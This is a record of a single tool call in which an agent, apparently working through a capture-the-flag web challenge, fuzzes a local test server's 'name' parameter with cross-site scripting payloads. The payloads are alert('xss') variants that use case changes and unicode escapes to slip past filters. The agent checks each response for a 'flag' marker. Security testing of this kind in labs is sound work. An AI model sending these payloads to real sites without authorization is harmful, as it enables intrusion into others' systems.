# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":6,"query":{"name":"{{list::row(alert('xss')|alert(\"xss\")|ALERT('xss')|alert('XsS')|alert(\\u0058SS)|alert(\"\\u0058SS\"))}}","save-packet":false},"regexp-match":"success_triangle|error_triangle|new_triangle|flag","url":"http://127.0.0.1:32847/page"},"identifier":"batch_case_variant_probe"}
```

